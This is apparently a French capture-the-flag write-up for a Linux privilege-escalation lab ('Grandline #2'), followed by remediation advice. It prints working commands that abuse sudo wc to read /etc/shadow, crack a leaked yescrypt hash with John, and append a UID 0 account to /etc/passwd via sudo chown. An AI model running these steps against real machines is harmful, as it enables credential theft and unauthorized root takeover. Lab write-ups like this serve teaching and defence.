# Grandline #2

- **Catégorie :** privesc
- **Difficulté :** medium (1481 pts)
- **Cible :** `10.10.0.17` (grandline)
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** accès `zoro` obtenu lors de Grandline #1
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Accès initial : zoro (SSH, cf. Grandline #1)
  └─> sudo -l  →  (root) NOPASSWD: /usr/bin/wc
        └─> wc --files0-from  = lecture de fichier arbitraire en root (GTFOBins)
              └─> lecture de /etc/shadow  →  hash yescrypt de luffy
                    └─> crack John (--format=crypt + rockyou)  →  luffy : onepiece
                          └─> su luffy  →  sudo -l  →  (root) NOPASSWD: /bin/chown
                                └─> chown de /etc/passwd  →  ajout d'un compte UID 0
                                      └─> su vers le compte root créé  →  root.txt  🏁
```

---

## Techniques utilisées

- Énumération des droits sudo (`sudo -l`)
- Abus de binaire sudo `wc` → lecture de fichier arbitraire en root (GTFOBins)
- Extraction de hash depuis `/etc/shadow`
- Cassage de hash yescrypt (`$y$`) avec John the Ripper (`--format=crypt`)
- Pivot latéral entre comptes utilisateurs (zoro → luffy)
- Abus de binaire sudo `chown` → réécriture de `/etc/passwd` (GTFOBins)
- Injection d'un compte UID 0 avec hash de mot de passe inline

## Outils utilisés

`sudo`, `wc`, `john`, `openssl`, `su`, `chown`, `cat`

---

## 1. Énumération des privilèges - `sudo -l`

Depuis la session `zoro` obtenue en Grandline #1 :

```bash
sudo -l
```

```
User zoro may run the following commands on grandline:
    (root) NOPASSWD: /usr/bin/wc
```

```bash
id
# uid=1000(zoro) gid=1000(zoro) groups=1000(zoro)
```

**Analyse :** `zoro` peut exécuter `/usr/bin/wc` **en root sans mot de passe**. `wc` n'écrit rien, mais possède l'option `--files0-from` qui en fait une **primitive de lecture de fichier arbitraire** (technique GTFOBins).

---

## 2. Lecture de fichiers arbitraires en root via `wc`

`wc --files0-from=F` lit dans `F` une liste de noms de fichiers (séparés par NUL) à compter. En pointant `F` vers un fichier sensible, `wc` interprète son **contenu** comme des noms de fichiers ; ces « fichiers » n'existant pas, `wc` **recrache le contenu dans ses messages d'erreur**.

```bash
sudo /usr/bin/wc --files0-from=/etc/shadow
```

```
wc: 'root:*:20689:...
     zoro:$y$j9T$mJLv1ALgE3jaPEVVEdHUf0$0eJDHLuGGQU1zAajFDnIgC2qQ75.kfg91SKjiABjPr2:...
     luffy:$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC:...': File name too long
```

**Observations :**
- `root:*` → le compte **root a un mot de passe verrouillé** (pas de login par mot de passe possible directement).
- On récupère le **hash yescrypt (`$y$`) de `luffy`** (uid 1001), un compte qui existe sur la machine (`/etc/passwd`) mais reste inaccessible pour l'instant.

> Note : le flag n'était **pas** à un emplacement standard. Ni `find / -name root.txt` (dossier `/root` illisible pour zoro) ni les sondes sur `/root/root.txt`, `/root/flag.txt`, etc. n'ont abouti - le fichier est volontairement mal nommé (cf. §6). Le pivot par `luffy` est la voie propre.

---

## 3. Cassage du hash de luffy (John the Ripper)

Le hash yescrypt n'est pas reconnu par le format natif de John (« No password hashes loaded ») → on force le format `crypt`, qui délègue à la libc (laquelle supporte yescrypt).

```bash
echo 'luffy:$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC:20696:0:99999:7:::' > luffy.shadow

john --format=crypt --wordlist=/usr/share/wordlists/rockyou.txt luffy.shadow
```

```
onepiece         (luffy)
1g 0:00:00:06 DONE ...
```

**Identifiants obtenus :** `luffy : onepiece`

> Rappel : le password renvoyé par l'API pour luffy en Grandline #1 (`ThisIsN0tMyPassword`) était un **leurre** - le vrai mot de passe système s'obtient uniquement en cassant le hash.

---

## 4. Pivot vers luffy & énumération sudo

```bash
su luffy          # onepiece
sudo -l
```

```
User luffy may run the following commands on grandline:
    (root) NOPASSWD: /bin/chown
```

**Analyse :** `luffy` peut exécuter `/bin/chown` **en root sans mot de passe**. `chown` permet de changer le propriétaire de **n'importe quel fichier** → on peut s'approprier `/etc/passwd` et le réécrire (technique GTFOBins).

---

## 5. Escalade root via `chown` sur `/etc/passwd`

**Principe :** `/etc/passwd` accepte encore un **hash de mot de passe en ligne** (2ᵉ champ) en lieu et place du `x` qui renvoie vers `/etc/shadow`. En s'appropriant le fichier, on peut y ajouter un **nouveau compte avec UID 0** (root) et un mot de passe connu.

```bash
# 1. Générer un hash SHA-512
openssl passwd -6 <motdepasse>
# -> $6$NeGmrQQlnj/pNf1A$upotCLWgx...

# 2. S'approprier /etc/passwd
sudo /bin/chown luffy:luffy /etc/passwd

# 3. Ajouter un compte UID 0 avec le hash inline
echo 'mathis:$6$NeGmrQQlnj/pNf1A$upotCLWgx...:0:0:root:/bin/bash' >> /etc/passwd

# 4. Basculer sur le compte root créé
su mathis         # <motdepasse>
```

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

**Root obtenu.**

---

## 6. Récupération du flag

Une fois root, le contenu de `/root` est enfin listable - le flag y était sous un **nom trompeur** (d'où l'échec des recherches précédentes sur `root.txt`) :

```bash
cd /root && ls
# ThisIsATre4sureDidYouExpectRootDotTXT.txt  scripts

cat ThisIsATre4sureDidYouExpectRootDotTXT.txt
```

```
EPI{********}
```

🏁 **Challenge validé (root).**

> Nettoyage recommandé après coup : `chown root:root /etc/passwd` et suppression de la ligne du compte ajouté.

---

## Remédiations (bonnes pratiques défensives)

- **N'accorder aucun binaire sensible en `sudo NOPASSWD`** sans analyse GTFOBins. `wc`, `chown` (comme `find`, `tar`, `vim`, `less`…) permettent une lecture ou une écriture arbitraire menant trivialement à root. Restreindre sudo à des commandes **sans options exploitables**, ou via des wrappers stricts.
- **`wc` en sudo = lecture de tout le système** (`/etc/shadow`, clés privées, secrets applicatifs). À proscrire.
- **`chown` en sudo = compromission totale** : réécriture de `/etc/passwd`, `/etc/shadow`, prise de possession de binaires SUID, etc.
- **Politique de mots de passe robustes** : le compte `luffy` est tombé car son mot de passe (`onepiece`) figure dans `rockyou`. Imposer des mots de passe longs et non présents dans les wordlists publiques.
- **Surveiller l'intégrité de `/etc/passwd` et `/etc/shadow`** (AIDE, auditd) : toute modification de propriétaire ou ajout d'un UID 0 doit lever une alerte.
- **Principe du moindre privilège** : ni `zoro` ni `luffy` n'avaient de raison légitime d'exécuter ces binaires en root.
